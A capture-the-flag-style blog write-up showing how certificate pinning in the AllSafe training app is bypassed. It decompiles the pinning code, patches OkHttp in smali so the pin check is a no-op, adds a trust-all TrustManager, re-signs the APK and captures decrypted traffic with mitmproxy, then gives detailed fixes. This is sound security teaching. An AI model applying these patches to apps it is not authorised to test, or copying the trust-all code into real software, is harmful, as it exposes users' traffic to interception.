# Pinning Isn’t a Wall: Bypassing OkHttp Certificate Pinning in an Android APK

*Subtitle: A hands-on AllSafe lab — no root, no Frida server, just apktool, smali, a debug key, and mitmproxy.*

<!--
Draft for Medium.
Suggested cover image: evidence/2.successful_connection_snackbar.png (or a crop of the challenge screen).
Suggested tags: Android, Android Security, Reverse Engineering, Cybersecurity, OWASP.
-->

![AllSafe Challenge 10 — Certificate Pinning](https://raw.githubusercontent.com/mb-eddie/Android_pwned/main/allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/evidence/1.challenge_brief.png)

*AllSafe Challenge 10: “Intercept traffic and bypass certificates.” The implementation is described as “fairly good” and the hint points to Frida or patching the APK.*

Certificate pinning is one of those controls that feels stronger than it is. We add a pin, the app stops trusting just any CA in the device store, and suddenly a proxy needs extra work. But pinning is still enforced **inside the client** — code running on a device the attacker may control.

In this lab I bypassed AllSafe’s certificate pinning by patching OkHttp inside the APK, re-signing it, and intercepting HTTPS traffic with mitmproxy. No root, no `su`, and no Frida server on the device. The final `[SEND REQUEST]` returned decrypted JSON in plaintext, and the app cheerfully displayed **“Successful connection over HTTPS!”**.

This is the full walkthrough: what the code did, why it was weak, how the patch worked, and what a production team should do instead.

## Why this matters

Certificate pinning narrows an app’s trust from “any system CA” to a specific certificate or public key for a host. On Android that is usually done with Network Security Configuration (`<pin-set>`) or a library such as OkHttp’s `CertificatePinner`.

It helps against machine-in-the-middle (MITM) attacks when the device or network has a rogue or corporate CA installed. It is a useful defense-in-depth control. It is **not** a server-side authentication mechanism, and it does not stop an attacker who can modify the APK, instrument the process, or replace the client entirely.

That last point is the heart of this lab. The app shipped as `android:debuggable="true"`, debug-signed, with no signature checks, no Play Integrity/SafetyNet attestation, and no tamper resistance. The pinning was real code, but it was client-side code with nothing protecting it.

## The lab

- **Target:** AllSafe (`infosecadventures.allsafe`) v1.5, Challenge 10 — Certificate Pinning `[HARD]`
- **Device:** Waydroid, Android 13 (API 33), x86_64
- **Access:** non-root ADB shell (`uid=2000(shell)`, `ro.debuggable=0`, no `su`, no `frida-server`)
- **Static tools:** jadx 1.5.7, apktool 2.7.0, smali 2.5.2
- **Dynamic tools:** mitmproxy 12.3.1, ADB, apksigner/zipalign (Android build-tools 34.0.0)
- **Endpoint:** `https://httpbin.io/json`
- **Library:** OkHttp 4.9.0 (observed via `User-Agent: okhttp/4.9.0`)

The full write-up, patch scripts, and evidence live in the [Android_pwned repository](https://github.com/mb-eddie/Android_pwned/tree/main/allsafe/weeks/week-06-webview-certificate-pinning).

## Finding the bug

### First, the manifest

More often than people expect, the fastest finding is in the manifest and build metadata:

```text
package:            infosecadventures.allsafe
versionName:        1.5
targetSdkVersion:   35
flags:              DEBUGGABLE, ALLOW_BACKUP, ...
```

A debuggable, debug-signed APK with no integrity checks is already a strong hint that a repackage-and-reinstall path will work.

The Network Security Configuration was equally simple:

```xml
<network-security-config>
    <domain-config cleartextTrafficPermitted="true">
        <domain includeSubdomains="true">infosecadventures.io</domain>
    </domain-config>
</network-security-config>
```

No `<pin-set>`. No `<debug-overrides>`. Cleartext is only allowed for one training-app domain; `httpbin.io` remains HTTPS-only. Because the app targets API 35, a user-installed mitmproxy CA would normally not be trusted by default either — so a bypass needs to address both the pinning logic and the platform trust manager.

### The pinning implementation

Decompiling `infosecadventures.allsafe.challenges.CertificatePinning` revealed an unusual flow. Rather than configuring a known pin, the app sends an initial request with an **intentionally invalid placeholder pin** and then parses the real fingerprints out of OkHttp’s failure message:

```java
private static final String INVALID_HASH =
        "sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";

private final List<String> hashes = new ArrayList();

private void extractPeerCertificateChain() {
    OkHttpClient client = new OkHttpClient.Builder()
        .certificatePinner(new CertificatePinner.Builder()
            .add("httpbin.io", INVALID_HASH)
            .build())
        .build();

    Request request = new Request.Builder()
        .url("https://httpbin.io/json")
        .build();

    client.newCall(request).enqueue(new AnonymousClass2());
}
```

The failure callback (`CertificatePinning$2.onFailure`) logs the full exception message, shows it in a snackbar, and then walks the message line by line looking for `sha256` values:

```java
String message = e.getMessage();
if (message != null) {
    hashes.clear();
    for (String line : message.split(System.getProperty("line.separator"))) {
        if (!line.trim().equals(INVALID_HASH)
                && line.trim().startsWith("sha256")) {
            String pin = line.trim().split(":")[0].trim();
            hashes.add(pin);
        }
    }
}
```

When the user taps `[SEND REQUEST]`, the app builds a new `CertificatePinner` from the harvested hashes and makes the “real” request:

```java
CertificatePinner.Builder pinner = new CertificatePinner.Builder();
for (String hash : hashes) {
    Log.d("ALLSAFE", hash);
    pinner.add("httpbin.io", hash);
}

OkHttpClient client = new OkHttpClient.Builder()
    .certificatePinner(pinner.build())
    .build();

client.newCall(new Request.Builder()
    .url("https://httpbin.io/json")
    .build()).enqueue(new AnonymousClass1());
```

On success, the response callback logs the full body under the `ALLSAFE` tag and displays `“Successful connection over HTTPS!”` when the HTTP status is 2xx.

### Why this is weak

There are several problems stacked on top of each other:

- **Pins are not configured statically.** The only built-in pin is a deliberately invalid placeholder. The “real” pins are learned at runtime.
- **Pins are harvested from exception text.** `SSLPeerUnverifiedException.getMessage()` is diagnostic output, not a trust anchor. Trust-on-first-use is bad enough; parsing pins out of an error string is worse. Whoever supplies the certificate chain on that first connection can influence what gets pinned.
- **Pinning is purely client-side and unprotected.** The enforcement point is ordinary OkHttp code inside an APK that can be decoded, patched, re-signed, and installed.
- **The build is easy to repackage.** `android:debuggable="true"`, a debug signing key, no signature checks, no Play Integrity/attestation, and no obfuscation of the OkHttp internals.
- **Diagnostics leak useful material.** Exception messages, harvested pin hashes, and complete response bodies are written to logcat under `ALLSAFE`.

The “fairly good” part is that there is a real `CertificatePinner` and HTTPS. The failure is architectural: the control lives entirely on the attacker-controlled client, and the pin bootstrap is trust-on-first-use.

## The bypass: five smali edits

To intercept traffic I patched five points in `smali_classes7` (the OkHttp code). Resources were left untouched, which also avoided rebuilding the APK’s resource table.

| Target | Change | Effect |
|---|---|---|
| `okhttp3.CertificatePinner.check$okhttp` | Body replaced with `return-void` | Pin enforcement never runs. |
| `okhttp3.internal.platform.Platform.platformTrustManager` | Return a custom `TrustAllTrustManager` | OkHttp accepts mitmproxy’s CA-signed certificate. |
| New `TrustAllTrustManager` | `checkServerTrusted` / `checkClientTrusted` are no-ops; empty accepted issuers | Trust-all TLS manager. |
| `okhttp3.internal.tls.BasicCertificateChainCleaner.clean` | Return the peer chain unchanged | Avoids chain cleanup failing against the trust-all manager’s empty issuer list. |
| `okhttp3.OkHttpClient$Builder.<init>` | Set an explicit HTTP proxy | Routes OkHttp through the lab proxy deterministically. |

The core pinning patch is tiny:

```smali
.method public final check$okhttp(Ljava/lang/String;Lkotlin/jvm/functions/Function0;)V
    .locals 0
    .param p1, "hostname"    # Ljava/lang/String;
    .param p2, "cleanedPeerCertificatesFn"    # Lkotlin/jvm/functions/Function0;

    return-void
.end method
```

The patch is applied by [`patch_smali.py`](https://github.com/mb-eddie/Android_pwned/blob/main/allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/artifacts/patch_smali.py) and wrapped by [`patch_apk.sh`](https://github.com/mb-eddie/Android_pwned/blob/main/allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/artifacts/patch_apk.sh), which decodes the original APK, patches smali, assembles the dex files, replaces them in the original zip, removes old signatures, zipaligns, and signs with the Android debug keystore.

The important commands look like this:

```bash
# Build the patched, re-signed APK on the lab host
cd allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/artifacts

PROXY_HOST="$HOST_BRIDGE_IP" PROXY_PORT=8080 \
  ./patch_apk.sh /path/to/allsafe.apk ./allsafe-patched-certpin-bypass.apk
```

Then start an intercepting proxy on the host:

```bash
MITM_FLOW_LOG=./mitm_flows.log \
  mitmdump --listen-host 0.0.0.0 --listen-port 8080 \
    -s ./mitm_addon.py -w ./mitm_flows.mitm
```

And install the patched APK on the Android device:

```bash
adb uninstall infosecadventures.allsafe || true
adb install ./allsafe-patched-certpin-bypass.apk
adb shell am start -n infosecadventures.allsafe/.MainActivity
```

The uninstall is needed because the patched APK is signed with a different certificate than the original. From there, open the navigation drawer → **Certificate Pinning** → **[SEND REQUEST]**.

## Proof: plaintext JSON from an “HTTPS” request

The mitmproxy addon logged the TLS SNI, request headers, response status, headers, and body. The relevant part of the successful request:

```text
[TLS] SNI=httpbin.io

===== 2026-12-20T08:15:40.380734+00:00 INTERCEPTED REQUEST =====
Host: httpbin.io
User-Agent: okhttp/4.9.0

===== INTERCEPTED RESPONSE =====
Status: 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 421

{
  "slideshow": {
    "author": "Yours Truly",
    ...
    "title": "Sample Slide Show"
  }
}
```

At `08:15:40.618` the app logged the same decrypted JSON body under the `ALLSAFE` tag. Immediately afterward, the UI showed the success snackbar:

![Successful connection over HTTPS snackbar](https://raw.githubusercontent.com/mb-eddie/Android_pwned/main/allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/evidence/2.successful_connection_snackbar.png)

*The app’s “Successful connection over HTTPS!” snackbar after the intercepted request.*

One earlier click in the same run returned a `502 Bad Gateway` from the upstream endpoint. The app logged that HTML error body too, but correctly did not show the success snackbar because `response.isSuccessful()` was false. That is a useful reminder: the snackbar is a UI indicator of a 2xx response, not proof that a pin was checked. The proxy flow and logcat are the real evidence.

The complete evidence set — screenshots, mitmproxy text/raw flows, logcat, patch diff, and APK verification — is indexed in the [evidence folder](https://github.com/mb-eddie/Android_pwned/tree/main/allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/evidence).

## What an attacker gains

In this lab the exposed data is harmless JSON from `httpbin.io`. In a production app with the same weaknesses, the consequence is much more serious:

- **Confidentiality:** all HTTPS request and response bodies handled by the OkHttp client are readable through the intercepting proxy — session tokens, API responses, PII, credentials, and internal identifiers.
- **Integrity:** the same position allows modifying requests or responses, replaying responses, or injecting fields, because the client no longer verifies that it is talking to the pinned server.
- **Threat model matters:** this particular APK-patching path requires the ability to install a modified APK on the device (or distribute a repackaged app). It is not a drive-by remote break of an unmodified, properly pinned release build. The network-MITM variant becomes possible once the client trust boundary is bypassed or a suitable CA is trusted.
- **Why it still matters:** mobile apps often assume pinning stops interception even when the device or client is compromised. Repackaged apps, compromised devices, malicious test builds, and enterprise proxy environments are all realistic contexts where client-side controls alone are not enough.

For this lab the local repackaging vector scores **CVSS 3.1 7.7 (High)** (`AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`). The network-MITM variant, once the client trust boundary is defeated, scores **7.4 (High)**.

## How to fix it

### 1. Pin statically, with backup pins

Do not send a probe request with a fake pin and do not parse trusts out of exception messages. Configure known SPKI pins at build time (or via a signed, authenticated update channel), and include at least one backup pin/intermediate key for rotation.

In Network Security Configuration:

```xml
<network-security-config>
    <base-config cleartextTrafficPermitted="false">
        <trust-anchors>
            <certificates src="system" />
        </trust-anchors>
    </base-config>
    <domain-config cleartextTrafficPermitted="false">
        <domain includeSubdomains="false">httpbin.io</domain>
        <pin-set expiration="2027-12-31">
            <pin digest="SHA-256">BASE64_SHA256_OF_LEAF_SPKI</pin>
            <pin digest="SHA-256">BASE64_SHA256_OF_BACKUP_SPKI</pin>
        </pin-set>
    </domain-config>
</network-security-config>
```

If the app uses OkHttp, configure the same static pins in `CertificatePinner` as well, since not every HTTP stack or library version honors NSC pinning automatically:

```java
OkHttpClient client = new OkHttpClient.Builder()
    .certificatePinner(new CertificatePinner.Builder()
        .add("httpbin.io", "sha256/BASE64_SHA256_OF_LEAF_SPKI")
        .add("httpbin.io", "sha256/BASE64_SHA256_OF_BACKUP_SPKI")
        .build())
    .build();
```

### 2. Fail closed and stop leaking pin material

- On a pin mismatch, reject the connection with a generic error. Do not display or log the full `SSLPeerUnverifiedException` chain.
- Remove `Log.d("ALLSAFE", hash)` and any response-body logging from production builds.
- Never fall back to an unpinned client after an error.

### 3. Make release builds harder to repackage

- Ship `android:debuggable="false"` and a release signing key; never publish a debug-signed APK.
- Do not ship `<debug-overrides>` or user-CA trust in production configuration.
- Add tamper-resistance checks (signature verification, Play Integrity API or equivalent) and verify attestation **server-side** for sensitive flows. Client-side checks alone can also be patched.
- Use R8/ProGuard and avoid exposing trivially patchable pinning internals. This is friction, not a guarantee.

### 4. Verify the fix like an attacker

1. Build a release APK and confirm `apksigner verify` reports the release certificate and `dumpsys package` no longer shows `DEBUGGABLE`.
2. Confirm statically there is no placeholder pin, no `getMessage()` pin harvesting, and a valid static pin set with backup pins.
3. Run a MITM test with a test proxy CA in a debug variant: the request should fail with a pinning/trust error and no body should be logged.
4. Rotate to the backup key and confirm the app still connects while the old pin is retired.
5. Attempt a re-signed repackage in a test environment and confirm integrity checks or server attestation reject it.

## Key takeaways

- **Certificate pinning is defense-in-depth, not a tamper-proof wall.** If the attacker controls the client binary, client-side checks can be removed or bypassed.
- **Trust-on-first-use pinning is not pinning.** Parsing pins from exception text makes the first connection the trust anchor — which is exactly the connection you are trying to protect.
- **Debuggable + debug-signed + no integrity checks = easy repackaging.** Combine release hardening and server-side attestation with pinning for sensitive flows.
- **Never log secrets or pin diagnostics.** Error messages and response bodies in logcat make exploitation and verification easier.
- **Correlate UI, proxy, and log evidence.** A success snackbar only proves a 2xx response — the decrypted request/response and matching timestamps are the proof of interception.

## Resources

- [Full write-up and artifacts — Android_pwned / Week 06](https://github.com/mb-eddie/Android_pwned/tree/main/allsafe/weeks/week-06-webview-certificate-pinning)
- [OWASP MASVS-NETWORK-2 — Identity pinning](https://mas.owasp.org/MASVS/controls/MASVS-NETWORK-2/)
- [OWASP MASVS-RESILIENCE-2 — Anti-tampering mechanisms](https://mas.owasp.org/MASVS/controls/MASVS-RESILIENCE-2/)
- [OWASP MASTG-TEST-0244 — Missing Certificate Pinning in Network Traffic](https://mas.owasp.org/MASTG/tests/android/MASVS-NETWORK/MASTG-TEST-0244/)
- [OWASP MASTG-TECH-0012 — Bypassing Certificate Pinning](https://mas.owasp.org/MASTG/techniques/android/MASTG-TECH-0012/)
- [OWASP MASTG-KNOW-0015 — Certificate Pinning](https://mas.owasp.org/MASTG-KNOW-0015)
- [Android Developers — Network security configuration](https://developer.android.com/privacy-and-security/security-config)
- [AllSafe training app](https://github.com/t0thkr1s/allsafe)

---

*All testing was performed against an intentionally vulnerable training application in my own lab, for education and defensive purposes. Do not test apps or systems you do not own or have explicit permission to assess.*

*Follow the series: #Android_pwned*
